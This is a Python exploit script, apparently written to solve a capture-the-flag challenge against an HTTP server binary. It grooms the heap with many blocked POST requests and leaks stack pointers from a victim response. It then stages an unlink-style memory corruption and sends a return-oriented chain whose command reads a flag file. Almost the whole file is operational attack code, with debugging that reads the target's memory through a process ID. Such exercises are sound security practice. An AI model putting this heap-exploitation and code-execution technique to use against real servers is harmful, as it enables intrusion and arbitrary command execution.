#!/usr/bin/env python3
from __future__ import annotations

import argparse
import importlib.util
import os
import socket
import struct
import sys
import time
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]


def load(name: str, path: Path):
    spec = importlib.util.spec_from_file_location(name, path)
    mod = importlib.util.module_from_spec(spec)
    assert spec and spec.loader
    sys.modules[name] = mod
    spec.loader.exec_module(mod)  # type: ignore[union-attr]
    return mod


remote = load("s52remote", ROOT / "solve" / "attempt-codex-52" / "source_self_remote.py")
s52 = remote.s52
p9 = remote.p9
p5 = s52.p5


def u64(buf: bytes) -> int:
    return struct.unpack("<Q", buf)[0]


def q(pid: int, addr: int) -> tuple[int, int]:
    buf = p9.read_mem(pid, addr, 0x10)
    return u64(buf[:8]), u64(buf[8:16])


def dump_words(pid: int, base: int, rels: list[int]) -> None:
    for rel in rels:
        print(f"  S{rel:+#x}: {q(pid, base + rel)}", flush=True)


def frame_for_slot(pid: int, data_slot: int):
    maps = p5.parse_maps(pid)
    chal_base = p5.base_for(maps, "/chal")
    frames = p5.readn_frames(pid, chal_base)
    return maps, next((f for f in frames if int(f["data_slot"]) == data_slot), None), frames


def host_only_pad_hlast(t) -> socket.socket:
    s = t.connect()
    s.sendall(b"GET /S52PAD HTTP/1.1\r\nHost: x\r\n")
    return s


def short_trigger_hlast_nodummy(t) -> socket.socket:
    s = t.connect()
    s.sendall(b"GET /S52TRIG HTTP/1.1\r\nK: " + s52.TRIG_MARK + b"V" * 9 + b"\r\nHost: x\r\n")
    return s


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", default="127.0.0.1")
    ap.add_argument("--port", type=int, default=9999)
    ap.add_argument("--no-ssl", action="store_true")
    ap.add_argument("--heap-base", type=lambda x: int(x, 0), required=True)
    ap.add_argument("--libc-base", type=lambda x: int(x, 0), required=True)
    ap.add_argument("--fd", type=int, default=31)
    ap.add_argument("--hit-index", type=int, default=0)
    ap.add_argument("--debug-pid", type=int, required=True)
    ap.add_argument("--send-primer", action="store_true")
    ap.add_argument("--send-chain", action="store_true")
    ap.add_argument("--host-pad", action="store_true")
    ap.add_argument("--no-trigger-dummy", action="store_true")
    ap.add_argument("--post-pad-fillers", type=int, default=0)
    args = ap.parse_args()

    t = remote.Target(args.host, args.port, not args.no_ssl)
    socks: list[socket.socket] = []
    old_len = 0x1F000
    old_tail = 0x800
    p9.VICTIM_LEN = old_len
    p9.VICTIM_PRIME = old_len - old_tail
    p9.P_TO_A_CHUNK = old_len
    p9.P_TO_B_CHUNK = old_len + 0x40

    try:
        remote.prewarm_hlast(t, p9.PRESPAWN)
        old_source_body = args.heap_base + 0x2760
        old_victim_body = old_source_body + 0x70
        old_source = remote.blocked_post_hlast(t, "/SRC23", -1, p9.SRC_MARKER); socks.append(old_source); time.sleep(0.03)
        for i in range(7):
            socks.append(remote.blocked_post_hlast(t, f"/FILLA{i}", 0x400, b"A")); time.sleep(0.005)
        old_victim = remote.blocked_post_hlast(t, "/VICTIM15", p9.VICTIM_LEN, b"V" * p9.VICTIM_PRIME); socks.append(old_victim); time.sleep(0.03)
        for i in range(7):
            socks.append(remote.blocked_post_hlast(t, f"/FILLB{i}", 0x400, b"B")); time.sleep(0.005)
        old_trigger = remote.two_header_trigger_hlast(t); socks.append(old_trigger); time.sleep(0.05)
        for i in range(7):
            socks.append(remote.blocked_post_hlast(t, f"/FILLC{i}", 0x400, b"C")); time.sleep(0.005)
        time.sleep(0.2)

        old_payload = remote.build_host_old_payload(old_source_body, old_victim_body, p9.VICTIM_LEN)
        old_source.sendall(old_payload[len(p9.SRC_MARKER):]); time.sleep(0.05)
        old_trigger.sendall(b"\r\n")
        tr = remote.recv_until(old_trigger, b"Try Harder.\n", limit=0x1000)
        print(f"old_trigger_ok={b'Try Harder.' in tr} len={len(tr)}", flush=True)

        source = remote.blocked_post_hlast(t, "/S52SRC", -1, s52.SRC_MARK); socks.append(source); time.sleep(0.025)
        for i in range(7):
            socks.append(remote.blocked_post_hlast(t, f"/S52F{i:02d}", 1024, b"Z")); time.sleep(0.025)
        if args.host_pad:
            pad = host_only_pad_hlast(t); socks.append(pad); time.sleep(0.025)
            for i in range(args.post_pad_fillers):
                socks.append(remote.blocked_post_hlast(t, f"/S52PF{i:02d}", 1024, b"Y")); time.sleep(0.025)
        trigger = short_trigger_hlast_nodummy(t) if args.no_trigger_dummy else remote.short_trigger_hlast(t)
        socks.append(trigger); time.sleep(0.25)

        old_victim.sendall(b"D" * (p9.VICTIM_LEN - p9.VICTIM_PRIME))
        old_body = remote.recv_body_prefix(old_victim, 0x3D0, timeout=1.0)
        hits = p9.scan_stack_ptrs(old_body)
        for idx, (off, ptr) in enumerate(hits[:8]):
            print(f"hit[{idx}] body+{off:#x} ptr={ptr:#x} data_slot={ptr - 0x28E0:#x}", flush=True)
        if args.hit_index >= len(hits):
            raise RuntimeError(f"missing hit index {args.hit_index}")
        data_slot = hits[args.hit_index][1] - 0x28E0

        maps, src_frame, frames = frame_for_slot(args.debug_pid, data_slot)
        if not src_frame:
            print("no matching source frame; frames:", flush=True)
            for f in frames:
                print(f"  fd={int(f['fd'])} len={int(f['length']):#x} nread={int(f['nread']):#x} data={int(f['data']):#x} slot={int(f['data_slot']):#x}", flush=True)
            return 2
        saddr = int(src_frame["data"])
        print(
            f"source_frame fd={int(src_frame['fd'])} data={saddr:#x} "
            f"nread={int(src_frame['nread']):#x} rbp={int(src_frame['rbp']):#x} "
            f"slot={data_slot:#x}",
            flush=True,
        )
        marker_hits = []
        for h in p5.find_bytes(args.debug_pid, s52.TRIG_MARK):
            mp = p5.mapping_for(maps, h)
            if mp and mp.contains(saddr):
                marker_hits.append(h)
        print("trigger_markers_same_arena=" + ", ".join(f"{h:#x}" for h in marker_hits), flush=True)
        for h in marker_hits:
            k_chunk = h - 0x22
            print(f"  marker={h:#x} guessed_k_chunk={k_chunk:#x} K-S={k_chunk - saddr:#x}", flush=True)
        print("before_stage:", flush=True)
        dump_words(args.debug_pid, saddr, [-0x10, 0, 0x10, 0x20, 0x30, 0x38, 0x40, 0x50, 0x60])

        stage = s52.build_source_stage(data_slot)
        print(f"stage_len={len(stage):#x} send_len={len(stage) - len(s52.SRC_MARK):#x}", flush=True)
        source.sendall(stage[len(s52.SRC_MARK):])
        time.sleep(0.05)
        print("after_stage_before_trigger:", flush=True)
        dump_words(args.debug_pid, saddr, [-0x10, 0, 0x10, 0x20, 0x30, 0x38, 0x40, 0x50, 0x60])

        trigger.sendall(b"\r\n")
        trig2 = remote.recv_until(trigger, b"Try Harder.\n", limit=0x1000)
        time.sleep(0.15)
        alive = os.path.exists(f"/proc/{args.debug_pid}") and Path(f"/proc/{args.debug_pid}/stat").read_text().split()[2] != "Z"
        print(f"source_trigger_resp_tryhard={b'Try Harder.' in trig2} len={len(trig2)} alive_after_unlink={alive}", flush=True)
        if alive:
            print(f"data_slot_q={u64(p9.read_mem(args.debug_pid, data_slot, 8)):#x}", flush=True)
            _, sf2, frames2 = frame_for_slot(args.debug_pid, data_slot)
            if sf2:
                print(f"after_unlink_frame data={int(sf2['data']):#x} nread={int(sf2['nread']):#x}", flush=True)
            if args.send_primer:
                source.sendall(b"Z")
                time.sleep(0.05)
                print(f"alive_after_primer={os.path.exists(f'/proc/{args.debug_pid}')}", flush=True)
            if args.send_chain:
                rbp = data_slot + 0x20
                saved_rip = rbp + 8
                cmd = b"cat /app/flag.txt flag.txt 2>/dev/null\x00"
                chain0 = s52.single_fd_chain(args.libc_base, [], None, saved_rip, args.fd)
                cmd_addr = saved_rip + len(chain0)
                chain = s52.single_fd_chain(args.libc_base, [], None, cmd_addr, args.fd)
                source.sendall(chain + cmd)
                try:
                    source.shutdown(socket.SHUT_WR)
                except OSError:
                    pass
                out = remote.recv_response(source, timeout=3)
                print(out[:512], flush=True)
        return 0
    finally:
        for s in socks:
            try:
                s.close()
            except OSError:
                pass


if __name__ == "__main__":
    raise SystemExit(main())
